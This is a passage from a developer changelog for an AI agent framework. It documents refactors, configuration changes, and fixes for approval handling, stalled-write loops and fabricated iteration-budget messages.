  §4 and §8, `docs/ROADMAP.md` §3.4, the guard docstrings in
  `kernel/config.py` and the budget-briefing comment in
  `kernel/turn_runner/__init__.py`) and the `.env`-prefix test that pins
  the cap default (`kernel/tests/test_config_env_prefix.py`).
- **Why:** The 4-iteration nudge fired during productive multi-iteration
  steps, pushing models that were still making progress; 7 leaves room for
  4–6 productive iterations before the kernel starts pushing, while the cap
  stays only 3 iterations beyond the threshold so the graded escalation
  (nudge → pause) keeps its shape. Both values remain overridable via
  `STAGE_NUDGE_THRESHOLD` / `STAGE_NUDGE_CAP` (or `LISA_`-prefixed shell
  env).

#### Documentation: router terminal actions vs. kernel lifecycle guards

- **What:** `sdk/router/README.md` gains a "Relationship to kernel lifecycle
  guards" section. The CEL terminal actions (`finish:` / `transition_to:`)
  are optional deployment config; the kernel's stuck-in-stage guards are
  framework invariants whose counter (durable cross-turn stage occupancy)
  is invisible to CEL bindings and whose graded response (nudge at
  `stage_nudge_threshold` → pause/terminate at `stage_nudge_cap`) a `finish`
  rule cannot express. The lifecycle resolver ranks a router decision above
  every kernel cap (only operator signals outrank it), so a matching
  `finish` preempts the guards and the guards remain the backstop when no
  rule matches or evaluation errors. Corrected stale guard references in
  `docs/ROUTER_DESIGN.md` and `docs/ROADMAP.md`: the module constants
  `_STAGE_NUDGE_THRESHOLD` (4) / `_STAGE_NUDGE_CAP` (6) no longer exist —
  they are `kernel.config.Settings` fields (`stage_nudge_threshold: 4`,
  `stage_nudge_cap: 9`, overridable via `STAGE_NUDGE_THRESHOLD` /
  `STAGE_NUDGE_CAP`), and cap expiry pauses/terminates rather than forcing
  a silent final completion. Fixed the contradicting "forces a final
  no-tools completion" comment on `Settings.stage_nudge_cap` to match the
  resolver's pause/terminate semantics.
- **Why:** The stage-nudge machinery and the router's CEL terminal actions
  overlap on paper (`tool_calls_so_far >= N` vs. a stage-stall counter);
  no doc explained why both exist, and the guard docs still described
  pre-resolver constants and truncate semantics.

#### `extension_runtime` cleanup: dead symbols removed, `context_items` endpoint enforced

- **What:** Trimmed `kernel/src/kernel/extension_runtime.py` to its live
  surface: removed the `ExtensionAnomalyDetector` callable alias (the
  anomaly-detection role moved to `kernel.intake.contracts.ProcessingLoop`;
  no producer or consumer existed anywhere) and the never-read
  `ExtensionRuntimeContext.complete_with_profile` field. Removed the stale
  `known_orphan=True` flag on the `lisa.extensions.context_items` entry in
  `kernel/src/kernel/testing/endpoint_registry.py` — the wip signal packs
  (cloudflare/github/stripe) had already migrated to the renamed group, so
  the flag was suppressing the producer test for a live endpoint
  (`test_endpoint_registry.py` now runs the producer assertion instead of
  skipping it). Updated the `extension_runtime.py` row in
  `kernel/README.md` accordingly. Also fixed the pack-scoped context
  boundary in `runtime/src/runtime/context_assembly.py`: the session-mapper call
  now derives `active_packs` from the active mode's
  `mode_provider_id` + `context_item_packs` front-matter, so
  pack-contributed `ContextItem` records are admitted in their own mode
  instead of being silently gated as `inactive_pack` (the omission made the
  entire `context_items` extension surface inert in production hosts).
- **Why:** Pre-release dead-surface audit: the kernel exports must all be
  live public API, and a registry flag describing a superseded migration
  state (`context_evidence` → `context_items`) was masking both the
  endpoint's producer test and the fact that no host had ever passed
  `active_packs` to the mapper.
- **Packs:** The wip signal packs in `../lisa-packs-wip` (cloudflare,
  github, stripe) were made current in the same pass: their processing
  loops and status operations were reading the deleted
  `UnifiedState.signal_snapshots` attribute (an `AttributeError` at
  runtime) and now resolve snapshots the same way the headroom reference
  pack does — typed `ProcessContext.collections` first, intake signal-item
  round-trip fallback second; their `context_items.py` builders got the
  missing `datetime` import fixed (latent `NameError`); cloudflare's
  `_mode.md` uses the live `context_item_packs` key instead of the dead
  `context_evidence_packs` (its own evidence was being excluded from its
  own mode); stale pre-rename nested `pyproject.toml`s declaring the dead
  `lisa.extensions.context_evidence` entry-point group were removed, along
  with the stale `build/`/`egg-info` litter; each pack gained
  `tests/test_processing.py` locking the migrated snapshot-resolution
  channels in place.
- **Removal:** `ExtensionAnomalyDetector` (type alias) and
  `ExtensionRuntimeContext.complete_with_profile` (field) are gone from
  `kernel/src/kernel/extension_runtime.py` — no producer, consumer, or
  entry-point group referenced either symbol in the framework, the public
  pack repo, or the wip pack repos. Hard-cutover contract: no shims or
  deprecated aliases. `AnomalyAlert` itself is live (intake/processing
  pipeline) and stays.

### Changed

#### God-object decomposition & structured subsystem packages (audit refactor)

- **What:**
  - **`HostRuntime` decomposition:** `runtime/src/runtime/runtime.py` is now a thin
    composition root grouping state into five sub-objects: `HostPaths`
    (`runtime_paths.py`), `ProviderRegistry` (`providers.py`), `HostServices`
    (`services.py`), `SessionState`, and `RuntimeResources` (`runtime.py`,
    which owns the async MCP pool lifecycle). All call sites now name their
    domain explicitly (`runtime.session.manifest`, `runtime.paths.thread_path`,
    `runtime.services.approval_service`).
  - **`TurnHooks` grouping:** Grouped 40+ flat extension fields into cohesive
    sub-dataclasses in `kernel/src/kernel/turn_hooks.py`: `ModelHooks`,
    `ContextHooks`, `OperationHooks`, `LifecycleHooks`, `WorkflowHooks`,
    `HostServiceHandles`, `TurnIdentity`, `RecallHooks`, and `ToolHooks`.
    `TurnHooks` now composes these (e.g. `hooks.models.complete`,
    `hooks.lifecycle.on_turn_complete`). Construction kwargs are grouped;
    legacy test ergonomics fold via `kernel/tests/turn_hooks_fold.py`.
  - **`kernel.turn_runner` package:** Split the 6,044-line `turn_runner.py`
    into a package (`kernel/turn_runner/`) with satellites `_result.py`
    (`TurnResult`), `_seams.py` (`ContextSeams`), `_streaming.py`
    (`StreamedCompletionAdapter`), `_defaults.py` (default hook fallbacks),
    and `_helpers.py` (slice dispatch, plan→step compilation). The engine
    resides in `__init__.py` so `mock.patch("kernel.turn_runner.<name>")`
    targets continue to intercept call-site reads.
  - **`runtime.approval` package:** Extracted the approval subsystem (~600 lines)
    from `handle_message.py` into `runtime/src/runtime/approval/` (`orchestration.py`
    + `presentation.py`). `handle_message.py` shrunk from 1,600 to 871 lines
    and now matches its documented three-phase pipeline. Import-time command
    registration side effects removed; `runtime.bootstrap.build_runtime()` now
    calls `register_builtin_host_commands()` explicitly.
  - **`runtime.thread` package:** Split `runtime/src/runtime/thread.py` into a package:
    `_store.py` (zstd-sealed persistence mechanics) + `_excerpt.py` (excerpt/manifest
    prompt-injection reads), re-exported through `__init__.py`.
  - **Layer fix:** Relocated `kernel/testing/runtime_factory.py` to
    `runtime/src/runtime/testing/runtime_factory.py` (`runtime.testing`), resolving the
    documented kernel→host layer inversion.
  - **Type narrowing:** Narrowed `Any`-typed fields on the grouped hook
    dataclasses and `HostServices` to real `Protocol`/dataclass types
    (`ApprovalService`, `RecoveryService`, `StateProvider`, `RouteCoordinator`,
    `TokenUsageTelemetryHandler`, etc.).

### Removed

#### Compatibility re-exports from `kernel.turn_runner` & `declarative`

- **What:** Removed compatibility re-exports from `kernel/src/kernel/turn_runner.py`
  (which formerly re-exported internal helpers from `turn_phases.*` for legacy
  test suites) and from `kernel/src/kernel/operations/declarative.py` (which
  aliased structured-output helpers). Updated all test files and host modules to
  import directly from their canonical `kernel.turn_phases.*` and `kernel.operations.*`
  modules. Cleaned up stale "DESIGN — re-exported by kernel.turn_runner" docstrings
  across `kernel/src/kernel/turn_phases/`.
- **Why:** The repository follows a hard-cutover contract; compatibility shims and
  stale aliases mask broken package configurations and cause cyclic import workarounds.

### Fixed

#### Kernel test baseline hardening & dispatch counter fix (Loop 1)

- **What:** Fixed 35 pre-existing test failures across the kernel test suite
  (bringing the failure baseline from 79 down to 44 with zero regressions):
  (1) `SDK_CONTENT_ROOTS` separator mismatch: `conftest_catalog.py` and
  `runtime/tests/conftest.py` now use `os.pathsep.join` instead of `";"`, fixing
  catalog root resolution on Linux;
  (2) `_augmented_ambient_catalog` fixture in `kernel/tests/conftest.py`:
  injects synthetic routable modes (`markdown`, `remember`, `ponder`,
  `search`, `coding`, `plan`) into the test catalog so pure mapping and
  handoff tests resolve their targets in isolated venvs without external
  packs installed;
  (3) migrated 12 test call sites in `test_turn_runner.py` from legacy
  `transition_stage(fork:...)` syntax to the current `fork` operation call
  contract;
  (4) `test_catalog_loader.py` updated to invoke `validate_workflow_catalog`
  rather than asserting validation exceptions on raw load;
  (5) fixed pre-src-layout path in `test_session_plan.py`;
  (6) fixed `except Exception:` dispatch-error path in
  `kernel/src/kernel/turn_runner.py`: failed dispatches now increment
  `total_tool_calls` so the empty-completion write-contract backstop cannot
  falsely re-arm after an attempted write failed.
- **Why:** The test suite had a red baseline (79 failures) that masked
  regressions and forced developers into `git stash` archaeology on every
  bugfix. Hardening the baseline provides a stable regression gate for the
  turn-loop refactoring.
- **Baseline:** Documented in `/memories/repo/kernel-test-baseline.md`.

### Added

#### `packstest` in-process pack test/eval harness

- **What:** New workspace member `packstest` (`lisa-packstest`) for testing
  content packs in-process, from source, in seconds — no install step, no
  catalog MCP subprocess, no model calls. Modules: `context`
  (`ToolContextFactory`), `store` (`MemoryWorkProductStore` double),
  `catalog` (`validate_pack`/`build_tool_catalog` via the real SDK scanners),
  `runner` (`run_tool`/`run_scenario`), `report` (`Trajectory`), `git`
  (offline repo fixture), and `case` (declarative evals under the `eval`
  marker). See `packstest/README.md`.
- **Why:** The production pack route (entry points → catalog subprocess →
  host wiring) is too slow for the edit-test-fix loop and surfaces failures
  as opaque turn errors. The harness activates a pack directly from its
  checkout and drives tools through the real contracts; failing evals name
  the exact tool and error. The coding pack's evals
  (`tests/evals/` in `lisa-pack-coding`) are the reference usage.
- **Baseline:** Harness self-tests in `packstest/tests/`; evals use the
  deterministic `eval` marker (no model calls, tmp-dir I/O only).

#### Structural yield surface on `HostCommandResult`

- **What:** `runtime.types.HostCommandResult` gains `yielded_question: str`, set
  by `handle_message` from `result.yielded.question` when a turn ends in the
  model's `yield` terminal action, with `data["yielded"]` mirroring the
  question for panel transports. Covered by `runtime/tests/test_host_command_result_yield.py`.
- **Why:** A yielded turn (the model asked the operator a question instead of
  finishing) was previously indistinguishable from a completed answer at the
  result boundary — the question prose flowed to transports as `text`. One-shot
  hosts (the CLI `once` command) rely on the typed field to fail fast with a
  dedicated exit code instead of writing the question into redirected output
  as if it were the requested artifact.

#### Turn decision telemetry (`turn.decision`) (Loop 7)

- **What:** Added per-iteration structured `turn.decision` event publishing to
  `hooks.context_seams.event_bus`. Each event carries `mode_id`, `iteration`,
  `turns_in_stage`, `action_type`, `action_reason`, `total_tool_calls`, `write_receipts`,
  and `read_receipts`. Documented the event payload in `docs/LOGGING.md`. Added a unit
  test in `kernel/tests/test_turn_decision.py` verifying event capture.
- **Why:** Post-incident reconstruction previously required manual log correlation across
  multiple local/remote jsonl files. Structured `turn.decision` events make turn progression
  and lifecycle decisions queryable in real-time.

#### Pure parent-turn completion contract resolver (Loop 2)

- **What:** Extracted the post-loop Phase 3 completion contract chain from
  `kernel/src/kernel/turn_runner.py` into a pure, typed resolver
  (`kernel.turn_phases._completion_contract.resolve_completion_contract`).
  Returns a tagged union (`AcceptTurn`, `PreexistingFailureBlock`,
  `SurfaceProseWithFootnote`, `ChatSoftAccept`, `ChatReadFootnote`,
  `BlockNoVerifiedWrite`). The parent turn loop in `_run_turn_inner` now
  calls the pure resolver and applies the decision. Added a dedicated unit test
  suite in `kernel/tests/test_completion_contract.py` covering all outcome variants.
- **Why:** The inline ~150-line post-loop chain mixed receipt verification,
  routing-misfire prose rescue, chat-mode softening, and unverified-write
  blocking with multiple mutable state checks. Extracting it into a pure,
  pack-blind function makes post-loop contracts independently testable and
  eliminates guard-interaction ordering bugs.
- **Tests:** `kernel/tests/test_completion_contract.py` (15 unit tests covering
  receipt verification, misfire surfacing, chat softening, strict blocks, and
  pre-existing failure blocks; all 15 passed), `kernel/tests/test_effect_receipts.py`
  (22 passed).

#### Phase 1 entry-phase extraction, typed turn state & loop import hoisting (Loop 5)

- **What:** (1) Extracted Phase 1 entry operations, resume-in-flight gate, and planner
  execution from `turn_runner.py` (~320 lines) into `kernel.turn_phases._entry.execute_entry_phase`
  returning a typed `EntryPhaseResult`;
  (2) Hoisted 9 per-iteration `_lifecycle` imports out of the `while` loop body in
  `turn_runner.py` to top level;
  (3) Strongly typed `_TurnState` in `kernel.turn_phases._turn_state`: fields `fork_results`
  and `effect_receipts` now carry concrete model types (`list[ForkChildResult] | None` and
  `list[EffectReceipt]`) rather than `list[Any]`;
  (4) Eliminated redundant 30-line `_build_minimal_context` duplication via parameterized
  `_build_entry_ctx` helper.
- **Why:** Reduces `_run_turn_inner` complexity, eliminates per-iteration import overhead
  in the hot tool loop, and provides typed guarantees for the mutable turn state.

#### Phase 2 capability dispatch extraction (Loop 6)

- **What:** Extracted the core capability dispatch machinery from `turn_runner.py`
  (~550 lines) into `kernel.turn_phases._dispatch.dispatch_capability`, which encapsulates:
  (1) in-process operation execution and fork/delegate result aggregation,
  (2) pack-tool execution with within-turn read caching,
  (3) MCP tool execution,
  (4) effect receipt capture and write receipt invariant enforcement,
  (5) consecutive-error streak tracking, and
  (6) recovery record settlement with fail-loud logging.
  Re-exported `read_cache_signature`, `format_read_abbreviation`, and `enforce_write_receipt`
  from `kernel.turn_runner` for backwards compatibility.
- **Why:** Replaces over 500 lines of complex nested dispatch logic in `_run_turn_inner`
  with a clean 40-line call, significantly reducing cyclomatic complexity and isolating
  tool execution side-effects into a modular, testable unit.

#### Turn scenario matrix & structured stalled-write trigger (Loop 3)

- **What:** Added a comprehensive scenario matrix suite in
  `kernel/tests/test_turn_scenario_matrix.py` (20 tests) codifying the
  cross-product of guard inputs across both the in-loop lifecycle resolver
  (`resolve_lifecycle_action`) and the post-loop completion contract resolver
  (`resolve_completion_contract`). Named matrix cells pin all 6 major historical
  incident patterns (08-03 fork-child read-loop, 08-27 read-receipt fix,
  09-02 write-announcement, 09-04 fetch_page read-loop burn, turn-70 prose discard,
  and 08-30 budget-claim fabrication). Restructured the stalled-write rescue in
  `kernel/src/kernel/turn_runner.py`: trigger is now structured (mode declares
  action tools, 0 write receipts, >=1 read receipt, 0 writes attempted, and
  either announcement prose or reaching `stage_nudge_threshold`), demoting
  `_STALLED_WRITE_PATTERNS` to guidance-line enrichment. Added regression test
  in `kernel/tests/test_effect_receipts.py` verifying the structured trigger on
  silent read loops.
- **Why:** Guard-intersection bugs historically arose because each guard was tested
  in isolation. The scenario matrix tests the cross-product of receipts, attempts,
  and mode kinds directly, preventing guard-interaction deadlocks.
- **Tests:** `kernel/tests/test_turn_scenario_matrix.py` (20 passed),
  `kernel/tests/test_effect_receipts.py` (23 passed).

#### Turn-loop invariant registry & fail-loud exception hardening (Loop 4)

- **What:** (1) Created `docs/lessons/turn-loop-invariants.md`, establishing an
  authoritative registry of all 12 active turn-loop invariants mapping each invariant
  to its code site, incident provenance, pinning unit test, and scenario matrix cell;
  (2) Replaced the git-blame comment in `kernel/src/kernel/turn_runner.py` with an
  explicit pointer to the invariant registry;
  (3) Hardened exception handling across `kernel/src/kernel/turn_runner.py` and
  `kernel/src/kernel/turn_phases/`: recovery settle errors now log with `exc_info=True`
  to prevent silent failures, and workflow position wrappers log debug diagnostics
  instead of blind exception swallows.
- **Why:** Incident memory was previously scattered in commit messages, CHANGELOG
  notes, and inline comments. The registry provides a single discoverable contract
  for why each guard exists, while fail-loud logging prevents silent failures from
  masking state corruption.

#### In-process MCP server mode (default for `lisa once`)

- **What:** First-party MCP servers (catalog, content, context, guard, memory,
  storage, thread) can now run in a single interpreter instance via the MCP
  SDK's in-memory transport, eliminating subprocess spawn overhead. This is
  the default for `lisa once` — single-turn execution no longer spawns 4+
  child processes. A new `RuntimeKind.IN_PROCESS` marks first-party servers
  for in-process connection; `MCPToolPool._connect_in_process` wires a
  `ClientSession` to each server's `MCPServer` instance via
  `create_client_server_memory_streams`, driving the server's lowlevel
  `run()` in a background `asyncio.Task`. The host injects a resolver
  callable (backed by `mcp_server.registry`) so the kernel never imports from
  `mcp_server`, preserving the architecture boundary.
- **Why:** Subprocess spawn is the dominant startup cost for `lisa once`.
  Running servers in-process cuts cold-start time significantly and simplifies
  debugging (single process, shared logging, no stdio pipes).
- **Tests:** `kernel/tests/test_mcp_in_process.py` (end-to-end in-process
  connect + list_tools + call_tool, missing-resolver and unknown-server
  error paths), `mcp_server/tests/test_in_process_registry.py` (registry
  lazy import + caching), `kernel/tests/test_mcp_launch.py` (compiler
  IN_PROCESS kind + log-path skip).

#### In-place pack updates: `/pack update`

- **What:** New `/pack update <pack>` and `/pack update --all` commands that
  upgrade installed packs in place. Both drivers read the pack's provenance
  entry in `installed-packs.json` and re-run the existing install core
  (`run_pack_install_sync`) with the recorded `source_ref`, so git pins,
  local paths, and PyPI refs all refresh through the same trust-validated
  path used by `/pack install`. Bundled packs (no install source) are
  rejected with an actionable message. `update --all` batches every
  runtime-installed pack and requests a single restart; per-pack failures do
  not stop the batch and are listed in the output.
- **Why:** Until now the only way to pick up a newer pack version was
  `/pack uninstall` + `/pack install` — or re-typing the original install
  spec by hand. The lock file already records exactly where each pack came
  from, so an in-place update is a thin loop over that record rather than a
  new resolution mechanism.
- **Tests:** `runtime/tests/test_pack_manager.py` (update from recorded source,
  unknown-pack and bundled-pack rejections, install-failure propagation,
  `--all` batching with bundled/empty-ref skips, no-op `--all`, partial
  failure reporting).

### Changed

#### Turn runner: routing-misfire prose surfacing (2026-09-02 executor block)

- **What:** When the synthesized-call required-params guard aborts a
  kernel-synthesized action-tool dispatch on a turn that dispatched ZERO
  real tools, the post-loop completion contract now surfaces the model's
  prose with the no-write warning footnote instead of replacing it with
  the `no_tools` hallucinated-success block. `_TurnState` gains
  `routing_misfire_prose`, set by the guard only when
  `total_tool_calls == 0`; the post-loop `_parent_no_tools` branch reads
  it and accepts the prose (never when a write was attempted or the
  prose is empty — an empty zero-dispatch turn still yields the honest
  redirect question).
- **Why:** The 2026-09-02 turn-70 executor misroute: a conversational
  question routed planner→thinker→reviewer→executor, the model answered
  entirely in prose with zero tool calls, the write-contract
  empty-completion backstop synthesized `coding_apply_patch` with `{}`,
  and the guard aborted — correctly avoiding a guaranteed validation
  failure, but its stated intent ("surfacing model prose") was then
  contradicted by the post-loop check, which classified the
  zero-receipt/zero-call turn as hallucinated success and discarded the
  model's answer. Answering a question is honest work even when routing
  put it in front of a write-contract mode.
- **Tests:** `kernel/tests/test_effect_receipts.py` (misroute prose
  surfaced with footnote, `no_tools` not fired; empty prose on an
  aborted dispatch yields for redirect instead of surfacing; 2 new
  tests).

#### Turn runner: write-announcement loop breakers (2026-09-02 incident)

- **What:** Two kernel fixes for the p920 stuck-loop where Lisa ended eight
  consecutive turns (thread turns 59–66) with narration ("Writing both
  files now") while the receipt ledger held only read receipts, so the
  user had to re-ask "continue" every turn. (1) **Truncated-stream
  rescue**: when the streaming path ends `finish_reason="length"` while
  tools were offered, the kernel retries the call once with a doubled
  `max_tokens` (bounded by the model's `context_window`) before accepting
  a narration-only aggregate — v1 streaming does not parse tool-call
  deltas, so a generation cut off mid-payload is indistinguishable from a
  narration-only completion and the announced write is silently lost.
  (2) **Stalled-write rescue**: when a natural completion announces a
  write (`_STALLED_WRITE_PATTERNS` commitment language) while the ledger
  shows zero write attempts but real read receipts, the kernel injects a
  one-shot Phase-7 dispatch directive (named action tools, "no narration
  before the tool call") into the next iteration's lifecycle briefing.
  Latched per turn via `stalled_write_rescue_fired` on `_TurnState`; the
  chat-mode completion contract still accepts an honest read-only turn
  after the single nudge. No kernel-synthesized write dispatch — an
  MCP-native action tool (`lisa-storage.write_file`) requires `path` +
  `content` the kernel cannot fabricate, so a synth is a guaranteed
  validation failure.
- **Why:** The empty-completion backstop requires `total_tool_calls == 0`
  (turn 60+ had read receipts), the midpoint write-nudge skips turns with
  read receipts (the 2026-08-27 read-receipt fix), and the chat-mode
  softening accepts dense content — three correct guards whose
  intersection left the announcement loop uncaught.
- **Tests:** `kernel/tests/test_streaming.py` (retry fires at 2x with a
  `context_window` cap; no retry without tools offered; 13 passed),
  `kernel/tests/test_effect_receipts.py` (rescue directive injected once
  and the follow-up write dispatches; honest dense answers untouched;
  one-shot latch; 18 passed).

#### Kernel config: dead settings removed, identity + context budgets migrated to host

- **What:** `kernel/config.py` cut to only settings the kernel actually
  reads. Removed as dead (zero consumers): `workspace_id_fallback` (kernel
  and sdk copies), the `memory_recall_*` / `memory_auto_capture_*` copies
  (hosts read their own copies in `runtime/config.py`), all eleven
  `passive_intelligence_*` fields (the layer was never wired), and the
  dead `state_container` / `intel_inbox_container` fields in
  `sdk/config.py`. Migrated out of the kernel: the nine `identity_*` scope
  defaults and the per-lane `context_budget_*` ceilings now live on
  `runtime/config.py` (`HostConfig`, env-overridable via
  `LISA_CONTEXT_BUDGET_*`); `TurnHooks` and `_build_minimal_context` fall
  back to plain personal-DM literals instead of kernel settings.
  `ContextBudgetAllocator.for_turn` now takes `enabled` / `lane_limits` /
  `token_char_ratio` as explicit parameters injected by the host call site
  instead of reading kernel settings; the kernel keeps only the shared
  chars-per-token estimate (`CONTEXT_BUDGET_TOKEN_CHAR_RATIO`) and the
  mapper scoring dicts. The duplicated
  `declarative_completion_max_tokens` / `_temperature` now have a single
  source of truth (kernel); `sdk/content/_catalog.py` reads them from
  `kernel.config`. The kernel `memory_recall_final_limit`-style duplicate
  went with it — `sdk.config` keeps only what packs read
  (`memory_recall_final_limit`, `external_signal_timeout_seconds`).
- **Why:** Every dead field was env-overridable surface area that silently
  did nothing — an operator tuning `LISA_PASSIVE_INTELLIGENCE_*` got no
  effect and no error. Identity defaults only mattered for bare/test hosts
  (the CLI host builder overrides all nine from its own config), and the
  context-budget lanes are an assembly/prompting product decision, not
  kernel mechanics. Both belong to the runtime.
- **Config:** New host env vars `LISA_CONTEXT_BUDGET_{ENABLED,
  CORE_MAX_TOKENS, RETRIEVAL_MAX_TOKENS, MEMORY_MAX_TOKENS,
  REFLECTION_MAX_TOKENS, HISTORY_MAX_TOKENS, OPERATIONAL_MAX_TOKENS,
  TOKEN_CHAR_RATIO}` (optional; dataclass defaults unchanged). Removed env
  names (`LISA_IDENTITY_*` never existed; `WORKSPACE_ID_FALLBACK` was never
  read) — a hard cutover with no aliases, per the framework's no-compat
  rule. Every remaining kernel setting now carries a complete standalone
  definition (what it bounds, what failure mode motivated it, the interplay
  with the budgets it shares a pool with).
- **Tests:** `kernel/context/tests/test_evidence_freshness_regression.py`
  now pins importability *and* the migration (asserts the removed fields
  stay removed) instead of asserting the dead fields existed;
  `test_turn_runner_tool_dispatch.py` and
  `test_config_env_prefix.py` updated for the literal identity defaults and
  the corrected `stage_nudge_cap` baseline (9); allocator tests construct
  budgets explicitly.

### Fixed

#### Approval resume across a process restart (recorded-owner identity + decision diagnostics)

- **What:** Three fixes for the 2026-09-04 tumbleweed3 `bash_run` approval
  strand: the turn entered `default`, handed off to `shell` mid-turn, and the
  pending invocation's identity carried `mode_id="shell"`. Every CLI
  invocation is a fresh process, so `current_mode_id` reset to the start mode
  and the `/approve <id>` identity rebuild no longer matched the saved
  invocation — the approval stranded and every retry rendered one ambiguous
  "not pending" message. (1) `_handle_approval_command` now falls back to the
  **recorded owner identity** when the live rebuild diverges but the session
  scope (user, workspace, surface, memory scope) still agrees; cross-user
  references are still rejected. (2) The approve/deny failure replies
  distinguish the actual state — already approved/denied/executed, expired
  (latched by the service during the failed attempt via a re-fetch), or a
  different session — instead of one "not pending" string. (3)
  `_recovery_identity_for_invocation` and the paired-stall `settle` call were
  updated to the trimmed `RecoveryIdentity` / `RecoveryRecord` contracts
  (no `session_plan_digest` / `conversation_id` / `blocks_workflow` /
  `failure_scope`): the removed `blocks_workflow=False` kwarg raised
  `TypeError` inside the broad `except`, so paired stalls silently never
  settled and re-yielded on every subsequent turn. `_discover_active_router`
  also degrades to "no router" on a missing `models.yaml` instead of aborting
  hook construction for manifest-less hosts.
- **Why:** The exact-match approval identity is turn-scoped state
  (`current_mode_id`) that does not survive the process boundary the CLI
  model implies; the persisted invocation is the durable owner claim. The
  no-logs CLI host needs the failure reason in the operator reply itself.
- **Tests:** `runtime/tests/test_approval_commands.py` (approve after a
  process-restart mode reset matches the recorded owner; decision-state and
  expiry diagnostics; cross-user rejection; paired-stall settle asserts
  without the removed fields — 18 passed). The pre-existing
  `kernel/tests/test_turn_runner_approval_handoff.py` failure was a stale
  test seam, not a kernel regression: the transition gate reads the catalog
  through `kernel.ipsar_fsm.get_workflow_catalog`, so patching only the
  `kernel.turn_runner` re-export left the real `default`-only catalog in
  charge of `is_routable_mode` — the handoff fell through to "Unknown
  transition target" and minted the approval in the entry mode. The test now
  patches the ipsar_fsm bindings (per the kernel test-seams rule) and pins
  the owning-mode propagation.

#### Post-approval continuation: record the action, then synthesize

- **What:** Follow-up on the tumbleweed3 approval flow after the
  recorded-owner fix landed. `/approve <id>` now executed the action
  correctly (recovery records show `bash_run` → `root` succeeded), but the
  flow dead-ended there: the raw tool output was returned to the terminal
  with no thread record and no model synthesis. The paused turn's history
  ended at the approval request, so the next turn's context excerpt showed
  the announced action as never-run — the model re-planned from the stale
  prompt and re-issued the exact command it had already executed (`whoami`
  twice). `_handle_approval_command` now: (1) appends a thread entry for the
  executed action carrying its `EffectReceipt`
  (`capability_id` = target, `effect` from the invocation, provenance
  `source: "host-approved"` + the approval request id) so the completion
  contract counts the action and later turns read an honest history; and
  (2) routes a continuation turn in the invocation's owning mode with a
  query framing the output as observed data ("`bash_run` executed
  successfully and returned this output … Continue the task … Do not
  re-run the approved action"). The command dispatcher and the
  affirmative-resume path accept the structured `HostCommandResult` the
  continuation returns, preserving `operator_exit`.
- **Why:** An approval is a handoff back to the paused task, not a terminal
  answer. Returning raw output alone drops the task: the model never sees
  the result, the user must re-ask, and the re-issue loop defeats the
  exact-action contract the approvals exist to enforce.
- **Tests:** `runtime/tests/test_approval_commands.py` — 19 passed: the six
  approve-path tests converted to a stubbed continuation turn (asserting
  the continuation query carries the action output and the report-only
  instruction), plus a new test pinning the thread entry: one
  `host-approved` entry with the `bash_run`/`execute` receipt, the raw
  output as `response_text`, the approval id in provenance, and the owning
  mode stamped even after a restart-mode reset.

#### Continuation turn is report-only (single-approval UX)

- **What:** Follow-up on the first double-approval run after the
  continuation landed. The first `/approve` executed the action correctly,
  but the continuation prompt ("Continue the task … complete any remaining
  steps") invited the model to plan more tool work — it issued a genuinely
  new `bash_run` seconds later, minting a second approval the operator had
  to type by hand. That second pause was the exact-action contract working
  (a different command needs a different approval; receipts are
  single-use), but the UX friction came from the continuation's framing.
  The continuation query now instructs report-only: report the result in
  plain prose, do not call any tools, do not re-run the approved action,
  do not start follow-up commands — the operator is watching and can ask
  for more work explicitly. Any further effectful action still goes
  through the approval gate; it just no longer fires unprompted from the
  synthesis turn.
- **Why:** This host may be a one-shot CLI process: every new effectful
  action inside the continuation turn pauses the turn for another approval
  the operator must type by hand. The approval gate's job is to pause
  un-approved actions; the continuation turn's job is to report what the
  approved action produced.
- **Tests:** the continuation assertions in
  `runtime/tests/test_approval_commands.py` pin the report-only wording
  ("Do not call any tools", "do not start follow-up commands"); suite
  19 passed.

#### Budget-claim loop on empty completions (`thread_read_range` redaction + honest fallback)

- **What:** Two fixes for the 2026-08-30 remote-box relapse where Lisa claimed
  "I've hit my iteration budget" after 1-2 model calls on every turn:
  (1) the `lisa-thread` MCP server now resolves the same
  `LISA_THREAD_REDACTION_ENABLED` / `LISA_THREAD_REDACTION_PATTERNS` env
  contract as the host and applies the policy to every served entry
  (`thread_read_range` / `thread_read_recent` / `thread_search`) — the host
  exports both variables to the subprocess in `runtime.mcp_pool`;
  (2) the kernel's post-loop fallback in `kernel.turn_runner` no longer
  fabricates "I've hit my iteration budget" when the iteration cap never
  fired — an empty final completion now yields an honest "the model returned
  an empty response" question, and the budget claim is reserved for the case
  where `iteration >= max_tool_iterations` actually held. An empty-completion
  break now logs `finish_reason` so remote boxes can diagnose WHY the provider
  returned nothing (truncation vs unextracted reasoning) without local jsonls.
- **Why:** The exact "I've hit my iteration budget for this turn." string was
  harness-authored at any empty-content exit, persisted to the thread, and
  re-read by the model as ground truth — relabeling a provider-side empty
  response as a budget event and re-firing every turn. The 2026-08-27
  redaction facility covered the host's in-process excerpt/manifest/search
  reads but not the read-only MCP server the model calls for deep history
  (`thread_read_range` was observed in the failing trace immediately before
  each relapse), and redaction cannot prevent the next fabrication — the
  kernel authored each one fresh from empty content.
- **Config:** No new env vars — the server reuses
  `LISA_THREAD_REDACTION_ENABLED` / `LISA_THREAD_REDACTION_PATTERNS` (and
  `none`) with hard-cutover semantics identical to the host contract.

### Removed

#### Checkpoint system entirely

- **What:** The checkpoint subsystem has been removed entirely and replaced
  with thread-based `/resume`. Removed: `CheckpointBundle` and
  `CheckpointTuning` models, the `on_checkpoint` hook, auto-checkpoint
  Phase 3.6, the `sdk/packs/checkpoint/` pack (`lisa-pack-checkpoint`),
  the `save_checkpoint`/`restore_checkpoint`/`list_checkpoints` storage
  tools, the `write_turn_history` destructive compaction write-back, and
  the `/checkpoint`/`/restore`/`/checkpoints`/`/proceed`/`/summarize-history`
  commands.
- **Why:** The checkpoint layer duplicated durability that the append-only
  thread store already provides. One durable substrate (the thread) plus
  recovery records for in-flight dispatch items covers the same ground
  with less surface area and fewer drift bugs.
- **Migration:** `StorageBackend.__init__` now deletes any existing
  `artifacts/checkpoints/` directory (best-effort `shutil.rmtree`). The
  directory is not recreated.

### Added

#### Thread-based `/resume` command

- **What:** The recovery pack now ships a `/resume [reply]` command that
  scans the thread tail for the most recent `yielded=True` entry and
  surfaces its `yield_question`, optionally alongside stalled recovery
  records.
- **Why:** Replaces the `/proceed` command's resume-from-yield behavior
  with a thread-derived source of truth — no separate checkpoint bundle
  to rehydrate.

#### `yielded` and `yield_question` fields on thread entries

- **What:** `append_thread_entry` now stamps `yielded=True` and
